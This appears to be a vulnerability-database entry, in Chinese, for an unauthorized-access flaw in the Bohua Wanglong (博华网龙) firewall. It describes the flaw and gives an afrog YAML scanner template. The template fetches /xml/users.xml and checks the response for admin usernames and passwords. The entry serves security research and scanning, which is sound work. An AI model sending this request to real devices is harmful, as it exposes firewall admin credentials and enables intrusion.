---
title: 'bohuawanglong-users-xml-password-leak: 博华网龙防火墙 users.xml 未授权访问'
cve: ''
severity: 高危
type: ''
vendor: ''
product: 博华网龙防火墙
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/bohuawanglong-users-xml-password-leak.yaml
biupoc_url: https://poc.biu.life/ti/BMK4GkRXqSauUDVbEP1ktLZH_0uICwSWmvrXo-3MyfZe8ZPUgepjvGIBuz_Rezep4rjuWtg9KvuNpwOAx39ybHKFmVU7gfG5ZVEzvSdDNmG_VqBNlFAlp5U7WsHdZQcPk2XHyJbuFkhD7BnfFA
references:
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/%E5%8D%9A%E5%8D%8E%E7%BD%91%E9%BE%99%E9%98%B2%E7%81%AB%E5%A2%99-users.xml-%E6%9C%AA%E6%8E%88%E6%9D%83%E8%AE%BF%E9%97%AE.md
- https://peiqi.wgpsec.org/wiki/iot/%E5%8D%9A%E5%8D%8E%E7%BD%91%E9%BE%99/%E5%8D%9A%E5%8D%8E%E7%BD%91%E9%BE%99%E9%98%B2%E7%81%AB%E5%A2%99%20cmd.php%20%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.html
- https://github.com/SleepingBag945/dddd/releases
- https://www.saury.net/poc-navigation
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/README.md
- https://github.com/DSO-Lab/pocscan
- https://www.ddosi.org/afrog/
---

# bohuawanglong-users-xml-password-leak: 博华网龙防火墙 users.xml 未授权访问

> 数据来源：[BiuPoC](https://poc.biu.life/ti/BMK4GkRXqSauUDVbEP1ktLZH_0uICwSWmvrXo-3MyfZe8ZPUgepjvGIBuz_Rezep4rjuWtg9KvuNpwOAx39ybHKFmVU7gfG5ZVEzvSdDNmG_VqBNlFAlp5U7WsHdZQcPk2XHyJbuFkhD7BnfFA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：博华网龙防火墙
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

博华网龙防火墙 users.xml文件 可被任意用户读取，其中包含登录的账号密码"博华网龙防火墙"

## PoC

```yaml
id: bohuawanglong-users-xml-password-leak

info:
  name: 博华网龙防火墙 users.xml 未授权访问
  author: zan8in
  severity: high
  verified: true
  description: |
    博华网龙防火墙 users.xml文件 可被任意用户读取，其中包含登录的账号密码
    "博华网龙防火墙"
  tags: bohuawanglong,usersxml,unauthorizedaccess
  created: 2025/08/15

rules:
  r0:
    request:
      method: GET
      path: /xml/users.xml
    expression: response.status == 200 && response.body.bcontains(b'name="admin"') && response.body.bcontains(b'pwd="')
expression: r0()
```

独立文件：[`pocs/2025/2025_bohuawanglong-users-xml-password-leak-博华网龙防火墙-users-xml-未授权访问.yaml`](../../pocs/2025/2025_bohuawanglong-users-xml-password-leak-博华网龙防火墙-users-xml-未授权访问.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/bohuawanglong-users-xml-password-leak.yaml
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/%E5%8D%9A%E5%8D%8E%E7%BD%91%E9%BE%99%E9%98%B2%E7%81%AB%E5%A2%99-users.xml-%E6%9C%AA%E6%8E%88%E6%9D%83%E8%AE%BF%E9%97%AE.md
- https://peiqi.wgpsec.org/wiki/iot/%E5%8D%9A%E5%8D%8E%E7%BD%91%E9%BE%99/%E5%8D%9A%E5%8D%8E%E7%BD%91%E9%BE%99%E9%98%B2%E7%81%AB%E5%A2%99%20cmd.php%20%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.html
- https://github.com/SleepingBag945/dddd/releases
- https://www.saury.net/poc-navigation
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/iot/README.md
- https://github.com/DSO-Lab/pocscan
- https://www.ddosi.org/afrog/
